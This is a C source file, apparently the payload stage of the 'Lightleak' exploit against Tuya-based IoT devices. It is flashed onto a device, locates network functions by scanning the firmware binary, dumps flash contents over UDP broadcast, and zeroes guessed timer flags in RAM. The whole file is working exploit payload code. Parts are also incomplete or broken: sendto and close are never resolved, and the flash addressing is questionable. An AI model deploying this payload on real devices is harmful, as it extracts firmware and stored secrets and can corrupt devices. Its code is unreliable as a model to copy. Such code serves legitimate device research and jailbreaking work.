/**
 * Proper Payload for Lightleak Exploit
 *
 * This is the C source code for the "proper payload" that gets written
 * to the device's flash and executed. It can read flash memory and send
 * it back via UDP packets.
 *
 * Build with ARM toolchain:
 * arm-none-eabi-gcc -mcpu=cortex-m0 -mthumb -Os -nostdlib -static \
 *   -Wl,-Tpayload.ld -o payload.elf payload.c
 * arm-none-eabi-objcopy -O binary payload.elf payload.bin
 */

#include <stdint.h>
#include <string.h>

/* Function pointers - filled by cmd_fill_intf() */
typedef struct {
    void (*flash_erase_sector)(uint32_t offset);
    void (*flash_write)(void *data, uint32_t offset, uint32_t length);
    void *(*memcpy)(void *dst, const void *src, uint32_t len);
} payload_intf_t;

static payload_intf_t intf = {0};

/* Network functions - found by searching app binary */
typedef struct {
    int (*socket_create)(int type);  /* 0=TCP, 1=UDP */
    int (*sendto)(int fd, void *data, uint32_t len, void *addr, uint16_t port);
    int (*close)(int fd);
} net_intf_t;

static net_intf_t net = {0};

/* Command codes */
#define CMD_FLASH_READ   0x01
#define CMD_STOP_TIMER   0x0E
#define CMD_FILL_INTF    0x10

/* Response structure */
#define RESPONSE_MAGIC   0x4C4C5253  /* "SRLL" */
typedef struct __attribute__((packed)) {
    uint32_t magic;
    uint32_t offset;
    uint16_t length;
    uint16_t seq;
    uint8_t  data[];
} flash_response_t;

/* Search patterns */
static const char sendto_fail_str[] = "sendto Fail,len:";

/**
 * Find a function by searching for a string reference.
 */
static uint32_t find_func_by_string(const char *str, uint32_t start, uint32_t end) {
    uint32_t str_len = strlen(str);

    /* Search for the string in the binary */
    for (uint32_t addr = start; addr < end - str_len; addr++) {
        if (memcmp((void*)addr, str, str_len) == 0) {
            /* Found the string, now find references to it */
            for (uint32_t ref = start; ref < end; ref += 2) {
                uint16_t instr = *(uint16_t*)ref;

                /* Check for LDR with PC-relative offset */
                if ((instr & 0xFF00) == 0x4800) {
                    uint8_t reg = instr & 0x07;
                    uint8_t word_offset = (instr >> 2) & 0x3F;
                    uint32_t load_addr = (ref & ~3) + 4 + word_offset * 4;

                    if (load_addr == addr || *(uint32_t*)load_addr == addr) {
                        /* Found a reference, search up for function prologue */
                        for (uint32_t func = ref; func >= start; func -= 2) {
                            /* PUSH {r4-r7, lr} = 0xB500 */
                            if ((*(uint16_t*)func & 0xFF00) == 0xB500) {
                                return func | 1; /* Thumb function */
                            }
                        }
                    }
                }
            }
        }
    }
    return 0;
}

/**
 * Parse a BL instruction to get target address.
 */
static uint32_t parse_bl(uint32_t bl_addr) {
    uint32_t instr = *(uint32_t*)bl_addr;

    /* BL instruction: 0xF000 0xF800 pattern */
    uint16_t hw1 = instr & 0xFFFF;
    uint16_t hw2 = instr >> 16;

    if ((hw1 & 0xF800) == 0xF000 && (hw2 & 0xD000) == 0xD000) {
        int32_t offset = ((hw1 & 0x7FF) << 12) |
                         ((hw2 & 0x7FF) << 1);
        /* Sign extend */
        if (offset & 0x400000) {
            offset |= 0xFF800000;
        }
        return bl_addr + 4 + offset;
    }
    return 0;
}

/**
 * Find network functions in app binary.
 */
static int find_network_functions(void) {
    /* Find ap_cfg_send_err_code by searching for "sendto Fail,len:" */
    uint32_t err_func = find_func_by_string(
        sendto_fail_str,
        0x10000,  /* App start */
        0x108700  /* App end */
    );

    if (err_func == 0) {
        return -1;
    }

    /* Search within the function for socket creation call site */
    /* movs r0, #1 followed by bl tuya_hal_net_socket_create */
    for (uint32_t addr = err_func; addr < err_func + 0x200; addr += 2) {
        uint16_t instr = *(uint16_t*)addr;

        /* movs r0, #1 */
        if (instr == 0x2001) {
            /* Next should be BL */
            uint32_t bl_target = parse_bl(addr + 2);
            if (bl_target) {
                net.socket_create = (void*)bl_target;
                break;
            }
        }
    }

    /* Find sendto and close similarly */
    /* ... (simplified for this example) */

    return (net.socket_create != 0) ? 0 : -1;
}

/**
 * Send a UDP response packet.
 */
static int send_response(uint32_t offset, const uint8_t *data, uint16_t len, uint16_t seq) {
    if (net.socket_create == 0) {
        return -1;
    }

    int fd = net.socket_create(1);  /* UDP */
    if (fd < 0) {
        return -1;
    }

    /* Build response packet */
    uint8_t packet[256];
    flash_response_t *resp = (flash_response_t*)packet;

    resp->magic = RESPONSE_MAGIC;
    resp->offset = offset;
    resp->length = len;
    resp->seq = seq;
    memcpy(resp->data, data, len);

    /* Send to the client IP and port */
    /* Destination IP is stored by the caller */
    /* Using broadcast for simplicity */
    uint8_t dest_addr[4] = {192, 168, 4, 255};
    net.sendto(fd, packet, sizeof(flash_response_t) + len, dest_addr, 6670);

    net.close(fd);
    return 0;
}

/**
 * Read flash and send chunks via UDP.
 */
static int cmd_flash_read(uint8_t *data, uint32_t offset, uint32_t length) {
    uint16_t seq = 0;
    uint16_t chunk_size = 128;  /* Max payload per packet */

    while (length > 0) {
        uint16_t read_len = (length > chunk_size) ? chunk_size : length;

        /* Read directly from flash (memory-mapped) */
        /* Need to account for CRC blocks in addressing */
        uint32_t logical_offset = offset;
        uint32_t physical_offset = (logical_offset / 32) * 34;

        /* Send the chunk */
        send_response(
            offset,
            (uint8_t*)(physical_offset),
            read_len,
            seq
        );

        offset += read_len;
        length -= read_len;
        seq++;

        /* Small delay to avoid overwhelming the network */
        for (volatile int i = 0; i < 10000; i++);
    }

    return 0;
}

/**
 * Stop the Tuya AP-config timeout timer.
 */
static int cmd_stop_timer(void) {
    /* Search for timer structures and disable them */
    /* This is device-specific and may need adjustment */

    /* Common timer structures are at fixed offsets */
    /* Timer disable register: write 0 to active flag */

    /* Search for tuya_timer_handle or similar */
    for (uint32_t addr = 0x20000000; addr < 0x20010000; addr += 4) {
        uint32_t val = *(uint32_t*)addr;
        /* Look for timer callback patterns */
        if ((val & 0xFFFF0000) == 0x00010000) {
            /* Possible timer structure, try to disable */
            *(uint32_t*)(addr + 8) = 0;  /* Clear timer active flag */
        }
    }

    return 0;
}

/**
 * Fill the interface structure with bootloader functions.
 */
static int cmd_fill_intf(uint8_t *data) {
    /* Data contains function addresses from stager search */
    uint32_t *addrs = (uint32_t*)data;

    intf.flash_erase_sector = (void*)addrs[0];
    intf.flash_write = (void*)addrs[1];
    intf.memcpy = (void*)0;  /* Use built-in */

    return 0;
}

/**
 * Main entry point - called by stager.
 */
int main(uint8_t *data, void *intf_ptr, uint32_t command) {
    /* Copy interface if provided */
    if (intf_ptr) {
        intf = *(payload_intf_t*)intf_ptr;
    }

    /* Find network functions */
    if (find_network_functions() != 0) {
        return -1;
    }

    /* Process command */
    switch (command) {
        case CMD_FLASH_READ: {
            uint32_t offset = *(uint32_t*)data;
            uint32_t length = *(uint32_t*)(data + 4);
            return cmd_flash_read(data + 8, offset, length);
        }

        case CMD_STOP_TIMER:
            return cmd_stop_timer();

        case CMD_FILL_INTF:
            return cmd_fill_intf(data);

        default:
            return -1;
    }
}
